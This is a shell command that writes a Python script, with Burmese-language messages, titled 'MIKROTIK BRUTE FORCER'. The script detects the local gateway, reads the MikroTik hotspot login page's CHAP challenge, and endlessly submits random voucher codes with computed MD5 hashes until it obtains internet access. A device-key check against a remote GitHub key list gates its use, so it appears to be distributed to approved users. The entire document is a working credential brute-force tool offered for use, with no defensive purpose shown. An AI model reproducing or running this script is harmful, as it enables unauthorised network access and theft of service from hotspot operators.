cat << 'EOF' > vote.py
import asyncio
import hashlib
import os
import random
import re
import string
import sys
import time
import aiohttp
import requests

KEYS_URL = "https://raw.githubusercontent.com/kaungzaw202t-spec/vote/main/keys.txt"
ID_FILE = os.path.expanduser("~/.vote_device_id")
CACHE_FILE = os.path.expanduser("~/.vote_approved_cache")


def get_device_key() -> str:
    if not os.path.exists(ID_FILE):
        with open(ID_FILE, "wb") as f:
            f.write(os.urandom(16))
    with open(ID_FILE, "rb") as f:
        raw_id = f.read()
    return hashlib.sha256(raw_id).hexdigest()[:16].upper()


def load_cached_keys() -> set[str]:
    if not os.path.exists(CACHE_FILE):
        return set()
    with open(CACHE_FILE, "r", encoding="utf-8") as f:
        return {line.strip().upper() for line in f if line.strip()}


def save_cached_keys(keys: set[str]) -> None:
    with open(CACHE_FILE, "w", encoding="utf-8") as f:
        for k in sorted(keys):
            f.write(k + "\n")


def fetch_approved_keys() -> set[str]:
    response = requests.get(KEYS_URL, timeout=8)
    response.raise_for_status()
    keys = {
        line.strip().upper()
        for line in response.text.splitlines()
        if line.strip() and not line.strip().startswith("#")
    }
    if keys:
        save_cached_keys(keys)
    return keys


def check_approval() -> bool:
    key = get_device_key()
    print(f"Your Device Key: {key}")
    print("ခွင့်ပြုချက် စစ်ဆေးနေပါသည်...")

    try:
        approved_keys = fetch_approved_keys()
    except requests.RequestException as exc:
        print(f"Online Key စာရင်းကို ချိတ်ဆက်မရပါ ({exc}) — Local cache ကို စစ်ဆေးနေပါသည်...")
        approved_keys = load_cached_keys()

    if key in approved_keys:
        print("ခွင့်ပြုချက် အောင်မြင်ပါသည်။")
        return True

    print("ခွင့်ပြုချက် မရှိသေးပါ။ Admin ဆီ ဒီ Key ကို ပို့ပေးပါ။")
    sys.exit(1)


def detect_gateway_ip() -> str:
    try:
        with open("/proc/net/route", "r", encoding="utf-8") as f:
            for line in f.readlines()[1:]:
                parts = line.strip().split()
                if len(parts) >= 3 and parts[1] == "00000000":
                    gw_hex = parts[2]
                    octets = [str(int(gw_hex[i:i+2], 16)) for i in (6, 4, 2, 0)]
                    return ".".join(octets)
    except Exception:
        pass
    return "10.10.10.254"


def generate_code(mode_choice: str, length: int) -> str:
    if mode_choice == "2":
        chars = string.ascii_letters
    elif mode_choice == "3":
        chars = string.ascii_letters + string.digits
    else:
        chars = string.digits
    return "".join(random.choices(chars, k=length))


def chap_hash(chap_id_hex: str, password: str, challenge_hex: str) -> str:
    chap_id = bytes.fromhex(chap_id_hex.strip())
    challenge = bytes.fromhex(challenge_hex.strip())
    return hashlib.md5(chap_id + password.encode("utf-8") + challenge).hexdigest()


async def fetch_challenge(session: aiohttp.ClientSession, login_url: str):
    try:
        async with session.get(login_url, timeout=6) as resp:
            html = await resp.text()
            m_chal = re.search(r"hexChallenge\s*=\s*['\"]([0-9a-fA-F]+)['\"]", html)
            m_id = re.search(r"chapId\s*=\s*['\"]([0-9a-fA-F]+)['\"]", html)
            if m_chal and m_id:
                return m_id.group(1), m_chal.group(1)
    except Exception:
        pass
    return None, None


async def is_internet_connected(session: aiohttp.ClientSession) -> bool:
    try:
        async with session.get("http://connectivitycheck.gstatic.com/generate_204", timeout=4, allow_redirects=False) as resp:
            return resp.status == 204
    except Exception:
        return False


async def main():
    print("\n╔════════════════════════════════════╗")
    print("║       MIKROTIK BRUTE FORCER        ║")
    print("╚════════════════════════════════════╝\n")

    print("Choose Mode:")
    print("  [1] Numbers Only (123)")
    print("  [2] Letters Only (Abc)")
    print("  [3] Mix (Abc + 123)")
    mode_choice = input("Your Mode (Enter = 1): ").strip()
    if mode_choice not in ("1", "2", "3"):
        mode_choice = "1"
    mode_label = {"1": "NUM", "2": "ABC", "3": "MIX"}[mode_choice]

    print("\nChoose Length:")
    print("  [1] 6 Characters (Default)")
    print("  [2] 7 Characters")
    print("  [3] 8 Characters")
    len_choice = input("Your Length (Enter = 2): ").strip()
    length = {"1": 6, "2": 7, "3": 8}.get(len_choice, 7)

    print(f"\n[✓] Setting: {length} Length | Mode: {mode_label}")
    print("[*] Auto-detecting Target...")
    gateway_ip = detect_gateway_ip()
    login_url = f"http://{gateway_ip}/login"
    print(f"    [+] Target IP   : {gateway_ip}")
    print(f"    [+] Login URL   : {login_url}")

    headers = {
        "User-Agent": "Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36",
        "Referer": f"http://{gateway_ip}/login",
    }

    tried = 0
    start_time = time.time()

    async with aiohttp.ClientSession(headers=headers) as session:
        if await is_internet_connected(session):
            print("[!] Internet ချိတ်ဆက်ပြီးသား ဖြစ်နေပါပြီ။")
            return

        print("\n[1] ပထမ challenge ရယူနေသည်...")
        chap_id, challenge = await fetch_challenge(session, login_url)
        if chap_id and challenge:
            print("[✓] Challenge ရပါပြီ။ (CHAP Mode)")
        else:
            print("[!] Challenge မတွေ့ပါ — Direct login form mode နဲ့ စမ်းပါမည်။")

        print("[2] Scan စတင် - အကန့်အသတ်မရှိ (Ctrl+C နှိပ်ရင် ရပ်မယ်)...\n")

        while True:
            code = generate_code(mode_choice, length)
            tried += 1

            if chap_id and challenge:
                payload = {
                    "username": code,
                    "password": chap_hash(chap_id, code, challenge),
                }
            else:
                payload = {
                    "username": code,
                    "password": code,
                }

            try:
                async with session.post(login_url, data=payload, timeout=6, allow_redirects=True) as resp:
                    body = await resp.text()
                    if "logged in" in body.lower() or "hotspot status" in body.lower() or await is_internet_connected(session):
                        print(f"\n\n[✓] FOUND / CONNECTED! Voucher Code: {code} (Tried: {tried})")
                        return
                    if tried % 25 == 0 and chap_id:
                        new_id, new_chal = await fetch_challenge(session, login_url)
                        if new_id and new_chal:
                            chap_id, challenge = new_id, new_chal
            except Exception:
                pass

            elapsed = max(time.time() - start_time, 0.1)
            speed = tried / elapsed
            print(f"\rTried: {tried} | Speed: {speed:.1f}/s | Current: {code}", end="", flush=True)
            await asyncio.sleep(0.2)


if __name__ == "__main__":
    check_approval()
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print("\n\n[!] Scan ကို ရပ်တန့်လိုက်ပါပြီ။")
EOF
